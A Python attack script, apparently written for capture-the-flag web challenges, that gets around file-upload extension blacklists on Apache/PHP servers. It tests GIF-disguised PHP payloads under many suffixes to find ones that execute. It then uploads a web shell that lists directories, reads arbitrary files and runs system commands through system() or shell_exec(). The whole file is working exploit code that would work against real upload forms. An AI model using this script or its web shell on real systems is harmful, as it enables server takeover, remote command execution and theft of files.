#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
web_upload_bypass.py —— 文件上传黑名单绕过 + 可执行后缀定位 + 读文件/命令

适用信号
--------
- 上传页明确提示「不要 PHP 文件」「还想去骗我」等，说明是**后缀黑名单 + 内容校验**
- 上传成功后响应里回显落盘路径（常见于 /var/www/html/uploads/<md5>.<ext>）
- 后端是 Apache + mod_php：<FilesMatch ".+\\.ph(p[345]?|t|tml)$"> 会执行
  `php / php3 / php4 / php5 / pht / phtml`，而黑名单往往只列了其中几个 → 漏网后缀可 getshell

本项目踩过的坑（判据务必保留）
------------------------------
判别「上传的文件是否被 PHP 执行」时，**不能只用 `marker in body`**：
标记串同时存在于「静态返回的文件原文」和「执行后的输出」里，会把静态返回全部误报成已执行。
正确判据：静态返回必然含 `<?php` 原文；执行后只剩 echo 输出。

用法
----
  python web_upload_bypass.py --url <上传页URL> --probe
  python web_upload_bypass.py --url <上传页URL> --read /var/www/html/flag.php
  python web_upload_bypass.py --url <上传页URL> --cmd "cat /fla*"
  python web_upload_bypass.py --url <上传页URL> --read /flag --suffix .pht --field file
"""
import argparse
import base64
import re
import sys
from urllib.parse import urlsplit

import requests

GIF = base64.b64decode("R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7")
MARK = "CTFUP_OK_9f3a"

BAN_HINT = re.compile(r"不要\s*PHP|PHP\s*文件|还想骗|非法|禁止|不允许|not\s*allow|forbidden", re.I)
PATH_RE = re.compile(
    r'(/var/www/html/[^\s<>"\']+?\.[A-Za-z0-9]+)'
    r'|((?:uploads?|files?|images?|img)/[A-Za-z0-9_.\-]+\.[A-Za-z0-9]+)',
    re.I,
)
FLAG_RE = re.compile(
    r'(DASCTF\{[^}]*\}|CTF2\{[^}]*\}|flag\{[^}]*\}|FLAG\{[^}]*\})', re.I
)

# 探测矩阵：基准（应静态） + 常见黑名单项 + 大小写/漏网 + 多后缀
CANDIDATES = [
    "x.gif", "x.jpg", "x.png",
    "x.php", "x.php5", "x.php3", "x.phtml",
    "x.pht", "x.phps", "x.pht5", "x.pHp", "x.PHP", "x.PhP",
    "x.php.jpg", "x.php.png", "x.php.gif", "x.php.zzz",
    "x.jpg.pht", "x.pHp.jpg", "x.php5.jpg",
]


def root_of(url):
    p = urlsplit(url)
    return "%s://%s" % (p.scheme, p.netloc)


def resolve_url(root, path):
    """把响应的落盘路径换算成可访问的 URL。"""
    if path.startswith("http"):
        return path
    if "/var/www/html/" in path:
        rel = path.split("/var/www/html/", 1)[1]
        return root.rstrip("/") + "/" + rel.lstrip("/")
    if path.startswith("/"):
        return root.rstrip("/") + path
    return root.rstrip("/") + "/" + path.lstrip("/")


def upload(sess, url, field, name, content, timeout=20):
    r = sess.post(url, files={field: (name, content, "image/gif")}, timeout=timeout)
    r.encoding = "utf-8"
    text = r.text
    m = PATH_RE.search(text)
    path = m.group(0) if m else None
    blocked = bool(BAN_HINT.search(text)) and path is None
    return path, text, blocked


def classify(body):
    """精确判别：静态返回含 <?php 原文；执行后只剩输出。"""
    if "<?php" in body:
        return "STATIC"
    if MARK in body:
        return "EXEC"
    return "?"


def probe_payload():
    return b"GIF89a\x01\x00\x01\x00\n<?php echo '" + MARK.encode() + b"'; ?>\n"


def do_probe(sess, url, field, root):
    payload = probe_payload()
    print("=== 后缀矩阵（内容统一为 GIF 图片马） ===")
    print("  %-16s %-8s %-8s %-34s %s" % ("文件名", "落盘", "判别", "落盘路径", "备注"))
    exec_suffixes = []
    for n in CANDIDATES:
        path, text, blocked = upload(sess, url, field, n, payload)
        if blocked or path is None:
            print("  %-16s %-8s %-8s %-34s %s" % (n, "否", "拦截", "-",
                  (re.search(r'<h[23]>(.*?)</h[23]>', text, re.S).group(1).strip()[:20]
                   if re.search(r'<h[23]>(.*?)</h[23]>', text, re.S) else "无路径")))
            continue
        target = resolve_url(root, path)
        r = sess.get(target, timeout=15)
        verdict = classify(r.text)
        if verdict == "EXEC":
            exec_suffixes.append((n, path))
        print("  %-16s %-8s %-8s %-34s len=%d" %
              (n, "是", verdict, path.split("/")[-1], len(r.content)))
    print("\n=== 真正被 PHP 执行的后缀 ===")
    for n, path in exec_suffixes:
        print("  %-16s -> %s" % (n, path))
    if not exec_suffixes:
        print("  （无）→ 考虑 .htaccess 或改走其它入口")
    return exec_suffixes


def php_shell(read_path=None, cmd=None):
    esc = lambda s: s.replace("\\", "\\\\").replace("'", "\\'")
    body = ["GIF89a\n<?php", 'echo "' + MARK + '\\n";']
    body.append('echo "===ROOT===\\n"; foreach (@scandir(\'/\') as $x) { echo $x." "; }')
    body.append('echo "\\n===HTML===\\n"; foreach (@scandir(\'/var/www/html\') as $x) { echo $x." "; }')
    if read_path:
        body.append('echo "\\n===READ ' + esc(read_path) + '===\\n";')
        body.append("echo @file_get_contents('" + esc(read_path) + "');")
        body.append('echo "\\n===GLOB===\\n"; foreach (@glob(\'/*flag*\') as $f) { echo "[".$f."] ".@file_get_contents($f)."\\n"; }')
    if cmd:
        body.append('echo "\\n===CMD===\\n";')
        body.append("if (function_exists('system')) { @system('" + esc(cmd) + "'); }")
        body.append("elseif (function_exists('shell_exec')) { echo @shell_exec('" + esc(cmd) + "'); }")
    body.append("?>")
    return ("\n".join(body)).encode("utf-8")


def extract_flag(text):
    m = FLAG_RE.search(text)
    return m.group(1) if m else None


def main():
    ap = argparse.ArgumentParser(description="文件上传黑名单绕过 / 可执行后缀定位")
    ap.add_argument("--url", required=True, help="上传页 URL")
    ap.add_argument("--field", default="file", help="文件字段名（默认 file）")
    ap.add_argument("--suffix", default=None, help="直接指定落盘后缀（跳过探测），如 .pht")
    ap.add_argument("--probe", action="store_true", help="只测绘后缀边界，不提 flag")
    ap.add_argument("--read", default=None, help="读取远程文件（默认 /var/www/html/flag.php）")
    ap.add_argument("--cmd", default=None, help="执行系统命令")
    ap.add_argument("--timeout", type=int, default=20)
    args = ap.parse_args()

    root = root_of(args.url)
    sess = requests.Session()

    if args.probe:
        do_probe(sess, args.url, args.field, root)
        return

    read_path = args.read if args.read is not None else "/var/www/html/flag.php"
    suffix = args.suffix
    if not suffix:
        found = do_probe(sess, args.url, args.field, root)
        if not found:
            print("\n[!] 没找到可执行后缀，无法继续", file=sys.stderr)
            sys.exit(2)
        suffix = "." + found[0][0].rsplit(".", 1)[1]
        print("\n[*] 自动选用后缀:", suffix)

    shell = php_shell(read_path=read_path, cmd=args.cmd)
    name = "shell" + (suffix if suffix.startswith(".") else "." + suffix)
    path, text, blocked = upload(sess, args.url, args.field, name, shell, args.timeout)
    if not path:
        print("[!] 上传未落盘：", text[:300], file=sys.stderr)
        sys.exit(3)
    target = resolve_url(root, path)
    out = sess.get(target, timeout=args.timeout).text
    print("\n=== shell 落盘 ===", path)
    print("=== 输出 ===")
    print(out[:8000])
    flag = extract_flag(out)
    print("\n=== flag ===", flag if flag else "未匹配到标准格式，见上方原文")


if __name__ == "__main__":
    main()
